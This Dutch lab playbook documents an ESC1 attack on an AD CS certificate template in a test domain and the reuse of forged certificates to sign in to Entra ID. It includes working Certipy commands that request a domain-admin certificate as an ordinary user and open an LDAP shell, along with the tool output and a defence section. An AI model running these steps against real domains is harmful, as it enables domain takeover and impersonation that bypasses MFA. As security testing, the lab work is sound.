---
title: "PB-10 ESC1 op CBA"
nav_order: 10
parent: "Playbooks"
---

# PB-10 ESC1 op CBA

| | |
|---|---|
| **Pad** | D |
| **Doel** | Een certificaat op andermans naam laten uitgeven en ermee aanmelden |
| **Tooling** | Certipy v5.1.0, `certmgr.msc`, Microsoft Edge (InPrivate) |
| **Waar** | Attacker Linux tegen DC met AD CS; browser tegen Entra ID |
| **Status** | Getest — geslaagd; aangevuld op 03/12/2026 (template, CBA-instellingen, aanvraag als gewone gebruiker, sign-in log). Het bewijs van de MFA-omzeiling in de cloud is nog niet sluitend |
| **Testplan** | 1.1 tot 1.4 |

De aanval misbruikt een certificaattemplate waarin "Supply in the request" aanstaat: de aanvrager kiest dan zelf op welke naam het certificaat wordt uitgegeven.

| Stap | Wat er gebeurt |
|---|---|
| 1 | Kwetsbare template in AD CS vinden: "Supply in the request" staat aan |
| 2 | Certificaat aanvragen op een zelfgekozen naam: voor de domeinbeheerder en voor een Entra-testgebruiker |
| 3 | Aanmelden met dat certificaat: on-prem met Certipy, in de cloud via de browser |

## Startcondities

**On-prem.**

- Windows Server als domain controller van `mfalab.local`, IP `192.168.10.10`, met de rol Active Directory Certificate Services (figuur 10.1).
- CA: `mfalab-WIN-USEK4ELNA6C-CA-1`, een root-CA met een zelfondertekend certificaat, geldig van 21/10/2026 tot 21/10/2031 (figuur 10.5).
- Kwetsbare template: `Copy of User`, een kopie van de standaardtemplate User waarin "Supply in the request" aanstaat.

**Entra ID.**

- Het root-certificaat van de CA is geëxporteerd als Base-64 encoded X.509 (`.cer`), zonder privésleutel (figuren 10.2 en 10.3), en geüpload onder Certificate authorities (figuur 10.4). Voor deze CA is geen CRL-endpoint ingevuld.
- Certificate-based authentication is ingeschakeld voor de groep `MFA3-CBA-groupZ` (figuur 10.6).
- Conditional Access-policy `MFA3-CBA-requireZ`: gebruikers `MFA3-CBA-groupZ`, target resources "All resources (formerly 'All cloud apps')", grant "Require multifactor authentication" (figuren 10.7 tot 10.9).
- Slachtoffer in de cloud: de testgebruiker `MFA3-CBA-user`.

**Aanvaller.** Linux-VM met Certipy v5.1.0, met netwerktoegang tot de DC.

**De template `Copy of User`** (vastgelegd op 03/12/2026).

| Instelling | Waarde | Figuur |
|---|---|---|
| Subject Name | "Supply in the request": de aanvrager kiest zelf de naam | 10.20 |
| Application policies (EKU) | Client Authentication, Encrypting File System, Secure Email | 10.21 |
| Inschrijfrechten | Authenticated Users: Read en Enroll. Elke domeingebruiker mag dus aanvragen | 10.22 |
| Manager-goedkeuring | Niet vereist (`Requires Manager Approval: False`) | 10.23 |
| Privésleutel | Exporteerbaar (`ExportableKey`) | 10.23 |

Dat zijn de drie voorwaarden voor ESC1 samen: de aanvrager kiest de naam, het certificaat mag dienen voor clientauthenticatie, en een gewone gebruiker mag inschrijven zonder goedkeuring.

**Entra CBA, tabblad Configure** (figuur 10.18).

| Instelling | Waarde |
|---|---|
| Protection level (standaard) | **Multi-factor**: een certificaat telt als MFA |
| Required affinity binding | Low |
| Regel per uitgever | Alleen voor een andere CA in de tenant (`lab-DC01-CA`: single-factor). Voor de CA van `mfalab` is er geen regel, dus de standaard geldt |
| Username binding | `PrincipalName` → `userPrincipalName` (low affinity); `RFC822Name` → `userPrincipalName` (low); `SKI` → `CertificateUserIDs` (high) |

Het certificaat telt dus als twee factoren, en de koppeling aan het account gebeurt op de UPN in het certificaat (low affinity). Dat is precies de combinatie die ESC1 bruikbaar maakt in de cloud: wie de UPN kiest, kiest het account, en krijgt er het MFA-bewijs bij.

**Conditional Access.** Een screenshot van 03/12/2026 toont een policy `12-MFA4-CBA-require` op **On**, voor All resources, met "specific users included and specific users excluded" (figuur 10.19).

{: .todo }
> - De policy op figuur 10.19 heet `12-MFA4-CBA-require`; de policy uit de oorspronkelijke test heette `MFA3-CBA-requireZ` en stond bij het aanmaken op Report-only (figuur 10.8). Nog te bevestigen: welke van de twee gold voor `MFA3-CBA-user` tijdens de aanmelding, en of de testgebruiker in de nieuwe policy is opgenomen. De gebruikers en de Grant-instelling van `12-MFA4-CBA-require` staan niet op de screenshot.
> - De datum van de oorspronkelijke test. De aanvullingen dateren van 03/12/2026.

## Uitvoering

**1. Kwetsbare template vinden.** De template `Copy of User` verschijnt in de lijst van aan te vragen certificaten met de melding "More information is required to enroll for this certificate" (figuur 10.10). Die melding verschijnt wanneer de aanvrager zelf de subjectnaam moet opgeven, wat het gevolg is van "Supply in the request".

Met Certipy zoek je kwetsbare templates zo op:

```
certipy find -u <gebruiker>@mfalab.local -p '<wachtwoord>' -dc-ip 192.168.10.10 -vulnerable
```

De uitvoer voor de template (figuur 10.23; de aanroep zelf staat niet op de screenshot):

```
Template Name                       : Copy of User
Certificate Authorities             : mfalab-WIN-USEK4ELNA6C-CA-1
Enabled                             : True
Client Authentication               : True
Enrollment Agent                    : False
Any Purpose                         : False
Enrollee Supplies Subject           : True
Certificate Name Flag               : EnrolleeSuppliesSubject
Private Key Flag                    : ExportableKey
                                      UseLegacyProvider
Extended Key Usage                  : Client Authentication
                                      Secure Email
                                      Encrypting File System
Requires Manager Approval           : False
```

**2. Certificaten aanvragen in `certmgr.msc`.** Personal → Certificates → All Tasks → Request New Certificate, template `Copy of User`, en dan via de melding de eigenschappen invullen. Op het tabblad Subject zijn een Common name en als Alternative name een User principal name opgegeven. Zo zijn twee certificaten aangevraagd:

| Certificaat | Common name | User principal name | Figuur |
|---|---|---|---|
| Domeinbeheerder | `administrator` | `administrator@mfalab.local` | 10.11 |
| Entra-testgebruiker | `DitMagAllesZijn` | `MFA3-CBA-user@apstudentan…` (domein van de tenant) | 10.12 |

De Common name speelt geen rol: het tweede certificaat heet `DitMagAllesZijn` en wordt toch aanvaard. Het account wordt bepaald door de UPN in de Subject Alternative Name.

Beide aanvragen slagen (figuur 10.13) en de certificaten staan daarna in de Personal store, uitgegeven door `mfalab-WIN-USEK4ELNA6C-CA-1` (figuur 10.14).

**3. Certificaat aanvragen met Certipy.** Vanaf de attacker, voor de domeinbeheerder:

```
certipy req -u Administrator@mfalab.local -p '<wachtwoord>' -dc-ip 192.168.10.10 -ca mfalab-WIN-USEK4ELNA6C-CA-1 -template "Copy of User" -upn administrator@mfalab.local
```

Certipy vraagt het certificaat aan via RPC en schrijft het met de privésleutel naar `administrator.pfx` (figuur 10.15).

Op 03/12/2026 is dezelfde aanvraag herhaald met een gewone domeingebruiker, `testuser@mfalab.local`:

```
certipy req -u 'testuser@mfalab.local' -p '<wachtwoord>' -ca 'mfalab-WIN-USEK4ELNA6C-CA-1' -template 'Copy of User' -upn 'administrator@mfalab.local' -dc-ip 192.168.10.10
```

De CA geeft ook dan een certificaat uit met UPN `administrator@mfalab.local` (figuur 10.24, Request ID 8). Dat is de eigenlijke escalatie van ESC1: een gewone gebruiker krijgt een certificaat op naam van de domeinbeheerder.

**4. On-prem aanmelden met het certificaat.**

```
certipy auth -pfx administrator.pfx -dc-ip 192.168.10.10 -ldap-shell
```

**5. In de cloud aanmelden met het certificaat.** In een InPrivate-venster van Microsoft Edge naar `myapps.microsoft.com`, het e-mailadres van `MFA3-CBA-user` invullen. Entra ID stuurt door naar `certauth.login.microsoftonline.com` en de browser vraagt welk certificaat gebruikt moet worden. Kies `DitMagAllesZijn` (figuur 10.17).

## Resultaat

**Geslaagd on-prem; in de cloud aangemeld met het vervalste certificaat.**

**On-prem.** Uitvoer van `certipy req`:

```
[*] Requesting certificate via RPC
[*] Request ID is 2
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@mfalab.local'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

Uitvoer van `certipy auth`:

```
[*] Certificate identities:
[*]     SAN UPN: 'administrator@mfalab.local'
[*] Connecting to 'ldaps://192.168.10.10:636'
[*] Authenticated to '192.168.10.10' as: 'u:MFALAB\\Administrator'
```

De DC aanvaardt het certificaat over LDAPS (poort 636) en opent een LDAP-shell als `MFALAB\Administrator` (figuur 10.16). Het certificaat bevat geen object-SID ("Certificate has no object SID"); de koppeling aan het account gebeurt dus alleen op de UPN.

**Cloud.** Entra ID vroeg na het e-mailadres om een certificaat en aanvaardde `DitMagAllesZijn`. De Authenticator-app was niet nodig.

**Sign-in log** (figuur 10.25). Entra registreerde op 03/12/2026 om 09:24 UTC een geslaagde aanmelding:

| Veld | Waarde |
|---|---|
| Status | Success |
| Authentication requirement | Single-factor authentication |
| Additional details | MFA requirement satisfied by claim in the token |

Het log bevestigt dat de aanmelding slaagde en dat het token een MFA-claim droeg: het certificaat telde als MFA. Het bewijs dat een MFA-policy daarmee is omzeild, is nog niet sluitend. In het veld "Authentication requirement" staat single-factor, wat erop wijst dat voor deze aanmelding geen Conditional Access-policy MFA eiste.

{: .todo }
> Om de omzeiling hard te maken, uit dezelfde logregel: de gebruiker en de applicatie (Basic info), het tabblad Authentication details (methode "X.509 Certificate", multi-factor) en het tabblad Conditional Access (welke policy is toegepast, met resultaat Success). Als daar geen policy met Require MFA staat, is de claim "MFA-policy omzeild" niet aangetoond en moet de test herhaald worden met de policy op On voor `MFA3-CBA-user`. Ook een screenshot van My Apps na het aanmelden ontbreekt nog.

## Kanttekeningen

- **De eerste aanvraag met Certipy gebeurde met het account Administrator zelf** en toonde dus nog geen escalatie. Dat is op 03/12/2026 rechtgezet met de aanvraag als `testuser` (figuur 10.24). Dat `testuser` geen bijzondere rechten heeft, staat niet op een screenshot; de inschrijfrechten voor Authenticated Users (figuur 10.22) maken het wel aannemelijk.
- **Aanmelden met het certificaat van `testuser` is niet getoond.** De aanvraag overschreef `administrator.pfx`, maar `certipy auth` met dat nieuwe certificaat is niet opnieuw vastgelegd. De screenshot van `certipy auth` (figuur 10.16) is die van de eerste test.
- **De aanvragen in `certmgr.msc`.** Onder welk account die gedaan zijn, is niet vastgelegd.
- **De privésleutel is exporteerbaar.** De template zet `ExportableKey` (figuur 10.23). Een uitgegeven certificaat is dus met sleutel en al te kopiëren naar een ander toestel; het is niet aan hardware gebonden.
- **Het certificaat voor de cloud stond in de Windows-certificaatstore.** De browser biedt het daarom rechtstreeks aan. Een aanvaller die met Certipy werkt, heeft een `.pfx` en moet die eerst importeren op het toestel waarmee hij aanmeldt.
- **Geen CRL-endpoint.** In Entra is voor de CA geen CRL-endpoint ingesteld (figuur 10.4). Entra controleert dan niet of een certificaat is ingetrokken; een vervalst certificaat blijft bruikbaar tot het vervalt. Dit is nog niet getest (testplan 1.6).

## Waarom de aanval slaagt

Het protocol zelf is niet gebroken. Entra ID vertrouwt elk certificaat dat door de geconfigureerde CA is uitgegeven en dat op een account past. De vraag "wie is deze gebruiker" is daardoor verschoven naar "wie mag bij deze CA een certificaat op die naam krijgen". Een fout in één template volstaat om elke gebruiker te imiteren, inclusief het MFA-bewijs.

De on-prem CA van `mfalab.local` geeft hier een certificaat uit met een UPN uit het domein van de Entra-tenant, een domein waarover die CA niets te zeggen heeft. Entra aanvaardt het toch, omdat de CA als vertrouwd is geüpload en de UPN op een account past.

## Verdediging

"Supply in the request" uitschakelen of manager-goedkeuring vereisen op templates met clientauthenticatie; inschrijfrechten beperken; sterke certificaatmapping in Entra CBA (op basis van uitgever en serienummer of SKI in plaats van alleen de naam); intrekkingscontrole afdwingen; de CA monitoren als een systeem van het hoogste niveau.

De controletest met de verdediging aan (testplan 1.5) is nog niet uitgevoerd.

## Bewijs

**De CA en de export van het root-certificaat.**

![Figuur 10.1 — Server Manager met de rollen AD CS, AD DS en DNS; de CA mfalab-WIN-USEK4ELNA6C-CA-1 in certsrv]({{ '/assets/img/pb10-01-server-manager-ca.jpg' | relative_url }})

![Figuur 10.2 — Export van het CA-certificaat als Base-64 encoded X.509 (.CER)]({{ '/assets/img/pb10-02-export-formaat.jpg' | relative_url }})

![Figuur 10.3 — Export afgerond: geen sleutels, alleen het certificaat]({{ '/assets/img/pb10-03-export-afgerond.jpg' | relative_url }})

**Configuratie in Entra ID.**

![Figuur 10.4 — Certificate authorities in Entra: de CA van mfalab staat als root-certificaat geregistreerd, zonder CRL-endpoint]({{ '/assets/img/pb10-04-entra-ca-overzicht.jpg' | relative_url }})

![Figuur 10.5 — Het CA-certificaat: uitgegeven aan en door mfalab-WIN-USEK4ELNA6C-CA-1, geldig van 21/10/2026 tot 21/10/2031]({{ '/assets/img/pb10-05-ca-certificaat.jpg' | relative_url }})

![Figuur 10.6 — Certificate-based authentication ingeschakeld voor MFA3-CBA-groupZ]({{ '/assets/img/pb10-06-cba-ingeschakeld.jpg' | relative_url }})

![Figuur 10.7 — Conditional Access: de policy geldt voor de groep MFA3-CBA-groupZ]({{ '/assets/img/pb10-07-ca-policy-gebruikers.jpg' | relative_url }})

![Figuur 10.8 — Policy MFA3-CBA-requireZ: target resources "All resources"; de schakelaar staat op dit moment op Report-only]({{ '/assets/img/pb10-08-ca-policy-target-resources.jpg' | relative_url }})

![Figuur 10.9 — Grant: Require multifactor authentication]({{ '/assets/img/pb10-09-ca-policy-grant.jpg' | relative_url }})

**De certificaten aanvragen.**

![Figuur 10.10 — De template Copy of User vraagt om extra informatie: de aanvrager moet zelf de naam opgeven]({{ '/assets/img/pb10-10-enrollment-waarschuwing.jpg' | relative_url }})

![Figuur 10.11 — Certificaat voor de domeinbeheerder: CN=administrator, UPN administrator@mfalab.local]({{ '/assets/img/pb10-11-upn-administrator.jpg' | relative_url }})

![Figuur 10.12 — Certificaat voor de Entra-testgebruiker: CN=DitMagAllesZijn, UPN van MFA3-CBA-user]({{ '/assets/img/pb10-12-upn-entra-gebruiker.jpg' | relative_url }})

![Figuur 10.13 — De aanvraag op Copy of User is geslaagd]({{ '/assets/img/pb10-13-enrollment-geslaagd.jpg' | relative_url }})

![Figuur 10.14 — Beide certificaten in de Personal store, uitgegeven door de CA van mfalab]({{ '/assets/img/pb10-14-certmgr-personal.jpg' | relative_url }})

**On-prem aanmelden.**

![Figuur 10.15 — certipy req: certificaat met UPN administrator@mfalab.local opgeslagen in administrator.pfx (wachtwoord onleesbaar gemaakt)]({{ '/assets/img/pb10-15-certipy-req.jpg' | relative_url }})

![Figuur 10.16 — certipy auth: aangemeld via LDAPS als MFALAB\Administrator]({{ '/assets/img/pb10-16-certipy-auth.jpg' | relative_url }})

**In de cloud aanmelden.**

![Figuur 10.17 — InPrivate-venster: certauth.login.microsoftonline.com vraagt een certificaat; DitMagAllesZijn wordt gekozen]({{ '/assets/img/pb10-17-certificaatkeuze-entra.jpg' | relative_url }})

**Aanvullingen van 03/12/2026: configuratie.**

![Figuur 10.18 — Entra CBA, tabblad Configure: standaard multi-factor, affinity binding Low, username binding op userPrincipalName]({{ '/assets/img/pb10-18-cba-instellingen.jpg' | relative_url }})

*Figuur 10.18 — Entra CBA, tabblad Configure: standaard multi-factor, affinity binding Low, username binding op `userPrincipalName`*

![Figuur 10.19 — Conditional Access-policy 12-MFA4-CBA-require: All resources, Enable policy op On]({{ '/assets/img/pb10-19-ca-policy-on.jpg' | relative_url }})

*Figuur 10.19 — Conditional Access-policy `12-MFA4-CBA-require`: All resources, Enable policy op On*

![Figuur 10.20 — Template Copy of User, tabblad Subject Name: "Supply in the request"]({{ '/assets/img/pb10-20-template-subject-name.jpg' | relative_url }})

*Figuur 10.20 — Template `Copy of User`, tabblad Subject Name: "Supply in the request"*

![Figuur 10.21 — Template Copy of User: Client Authentication bij de application policies]({{ '/assets/img/pb10-21-template-application-policies.jpg' | relative_url }})

*Figuur 10.21 — Template `Copy of User`: Client Authentication bij de application policies*

![Figuur 10.22 — Template Copy of User, tabblad Security: Authenticated Users hebben Read en Enroll]({{ '/assets/img/pb10-22-template-security.jpg' | relative_url }})

*Figuur 10.22 — Template `Copy of User`, tabblad Security: Authenticated Users hebben Read en Enroll*

![Figuur 10.23 — certipy find: Enrollee Supplies Subject en Client Authentication staan op True, geen manager-goedkeuring]({{ '/assets/img/pb10-23-certipy-find.jpg' | relative_url }})

*Figuur 10.23 — `certipy find`: Enrollee Supplies Subject en Client Authentication staan op True, geen manager-goedkeuring*

**Aanvullingen van 03/12/2026: aanval en resultaat.**

![Figuur 10.24 — certipy req als de gewone gebruiker testuser: certificaat met UPN administrator@mfalab.local (wachtwoord onleesbaar gemaakt)]({{ '/assets/img/pb10-24-certipy-req-testuser.jpg' | relative_url }})

*Figuur 10.24 — `certipy req` als de gewone gebruiker `testuser`: certificaat met UPN `administrator@mfalab.local` (wachtwoord onleesbaar gemaakt)*

![Figuur 10.25 — Sign-in log: Success, "Single-factor authentication", "MFA requirement satisfied by claim in the token"]({{ '/assets/img/pb10-25-signin-log.jpg' | relative_url }})

*Figuur 10.25 — Sign-in log: Success, "Single-factor authentication", "MFA requirement satisfied by claim in the token"*
